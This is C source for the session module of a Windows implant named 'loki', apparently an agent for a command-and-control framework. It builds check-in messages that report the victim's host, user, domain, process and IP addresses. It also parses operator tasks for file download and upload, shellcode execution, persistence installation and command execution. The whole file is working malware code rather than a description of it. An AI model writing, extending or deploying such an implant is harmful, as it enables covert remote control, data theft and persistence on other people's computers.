#include "loki/session.h"

#include "loki/protocol.h"
#include "loki_config.h"

#include <windows.h>

#include <string.h>

static bool write_identity_text(loki_writer *writer, const char *value)
{
    return loki_write_text8(writer, value, strlen(value));
}

bool loki_session_build_checkin(const loki_identity *identity,
                                 uint8_t *frame,
                                 size_t frame_capacity,
                                 size_t *frame_length)
{
    uint8_t body[LOKI_MAX_BODY];
    loki_writer writer;
    uint8_t index;
    bool success;

    loki_writer_init(&writer, body, sizeof(body));
    success = loki_write_bytes(&writer, LOKI_PAYLOAD_UUID, LOKI_UUID_SIZE) &&
              loki_write_u32(&writer, identity->pid) &&
              loki_write_u8(&writer, identity->integrity_level) &&
              loki_write_u8(&writer, 1U) &&
              loki_write_u8(&writer, identity->ip_count) &&
              loki_write_u8(&writer, 0U) &&
              loki_write_u32(&writer, identity->os_build) &&
              write_identity_text(&writer, identity->host) &&
              write_identity_text(&writer, identity->user) &&
              write_identity_text(&writer, identity->domain) &&
              write_identity_text(&writer, identity->process_name);
    for (index = 0U; success && index < identity->ip_count; ++index) {
        success = write_identity_text(&writer, identity->ips[index]);
    }
    if (success) {
        success = loki_frame_encode(LOKI_CHECKIN_REQUEST, body, writer.length,
                                     frame, frame_capacity, frame_length);
    }
    SecureZeroMemory(body, sizeof(body));
    return success;
}

bool loki_session_parse_checkin(const uint8_t *frame_data,
                                 size_t frame_length,
                                 uint8_t callback_uuid[LOKI_UUID_SIZE])
{
    loki_frame_view frame;
    loki_reader reader;
    uint8_t status = 0U;

    if (!loki_frame_decode(frame_data, frame_length, &frame) ||
        frame.kind != LOKI_CHECKIN_RESPONSE) {
        return false;
    }
    loki_reader_init(&reader, frame.body, frame.body_length);
    return loki_read_bytes(&reader, callback_uuid, LOKI_UUID_SIZE) &&
           loki_read_u8(&reader, &status) && status == 1U &&
           loki_reader_done(&reader);
}

bool loki_session_build_task_request(uint8_t *frame,
                                      size_t frame_capacity,
                                      size_t *frame_length)
{
    const uint8_t body[] = {(uint8_t)LOKI_MAX_TASKS};
    return loki_frame_encode(LOKI_TASK_REQUEST, body, sizeof(body),
                              frame, frame_capacity, frame_length);
}

static bool read_task_filename(loki_reader *reader, loki_task *task)
{
    const uint8_t *filename;
    uint8_t length;

    if (!loki_read_text8(reader, &filename, &length) || length == 0U) {
        return false;
    }
    memcpy(task->filename, filename, length);
    task->filename[length] = '\0';
    task->filename_length = length;
    return true;
}

static bool read_task_text16(loki_reader *reader,
                             char *output,
                             size_t capacity,
                             uint16_t *output_length)
{
    const uint8_t *value = NULL;
    uint16_t length = 0U;

    if (capacity == 0U || output_length == NULL ||
        !loki_read_text16(reader, &value, &length) ||
        length >= capacity || (length != 0U && value == NULL) ||
        (length != 0U && memchr(value, 0, length) != NULL)) {
        return false;
    }
    if (length != 0U) {
        memcpy(output, value, length);
    }
    output[length] = '\0';
    *output_length = length;
    return true;
}

static bool parse_one_task(loki_reader *reader, loki_task *task)
{
    uint8_t command;

    ZeroMemory(task, sizeof(*task));
    if (!loki_read_bytes(reader, task->uuid, LOKI_UUID_SIZE) ||
        !loki_read_u8(reader, &command) ||
        command < LOKI_COMMAND_ENVIRONMENT_PROBE ||
        command > LOKI_COMMAND_EXEC) {
        return false;
    }
    task->command = (loki_command_id)command;
    switch (task->command) {
    case LOKI_COMMAND_ENVIRONMENT_PROBE:
        break;
    case LOKI_COMMAND_DOWNLOAD:
        if (!read_task_filename(reader, task)) {
            return false;
        }
        break;
    case LOKI_COMMAND_UPLOAD:
        if (!loki_read_bytes(reader, task->file_id, LOKI_UUID_SIZE) ||
            !read_task_filename(reader, task) ||
            !loki_read_u64(reader, &task->expected_size) ||
            !loki_read_bytes(reader, task->expected_sha256,
                              LOKI_SHA256_SIZE)) {
            return false;
        }
        break;
    case LOKI_COMMAND_SHELLCODE_EXECUTE:
        if (!loki_read_bytes(reader, task->file_id, LOKI_UUID_SIZE) ||
            !loki_read_u64(reader, &task->expected_size) ||
            !loki_read_bytes(reader, task->expected_sha256,
                              LOKI_SHA256_SIZE)) {
            return false;
        }
        break;
    case LOKI_COMMAND_PERSIST:
        if (!loki_read_u8(reader, &task->persist_action) ||
            (task->persist_action != LOKI_PERSIST_INSTALL &&
             task->persist_action != LOKI_PERSIST_REMOVE)) {
            return false;
        }
        break;
    case LOKI_COMMAND_EXEC:
        {
            uint16_t timeout_seconds = 0U;
            if (!read_task_text16(reader, task->exec_program,
                                   sizeof(task->exec_program),
                                   &task->exec_program_length) ||
                task->exec_program_length == 0U ||
                !read_task_text16(reader, task->exec_flags,
                                   sizeof(task->exec_flags),
                                   &task->exec_flags_length) ||
                !read_task_text16(reader, task->exec_command,
                                   sizeof(task->exec_command),
                                   &task->exec_command_length) ||
                task->exec_command_length == 0U ||
                !loki_read_u16(reader, &timeout_seconds) ||
                timeout_seconds == 0U ||
                timeout_seconds > LOKI_EXEC_MAX_TIMEOUT ||
                !loki_read_u32(reader, &task->exec_max_output_bytes) ||
                task->exec_max_output_bytes == 0U ||
                task->exec_max_output_bytes > LOKI_EXEC_MAX_OUTPUT) {
                return false;
            }
            task->exec_timeout_seconds = timeout_seconds;
        }
        break;
    default:
        return false;
    }
    task->present = true;
    return true;
}

bool loki_session_parse_task_response(const uint8_t *frame_data,
                                       size_t frame_length,
                                       loki_task *tasks,
                                       size_t max_tasks,
                                       size_t *task_count)
{
    loki_frame_view frame;
    loki_reader reader;
    uint8_t count;
    size_t index;

    if (tasks == NULL || task_count == NULL || max_tasks == 0U ||
        max_tasks > LOKI_MAX_TASKS ||
        !loki_frame_decode(frame_data, frame_length, &frame) ||
        frame.kind != LOKI_TASK_RESPONSE) {
        return false;
    }
    loki_reader_init(&reader, frame.body, frame.body_length);
    if (!loki_read_u8(&reader, &count) || count > max_tasks) {
        return false;
    }
    ZeroMemory(tasks, max_tasks * sizeof(*tasks));
    for (index = 0U; index < count; ++index) {
        if (!parse_one_task(&reader, &tasks[index])) {
            return false;
        }
    }
    if (!loki_reader_done(&reader)) {
        return false;
    }
    *task_count = count;
    return true;
}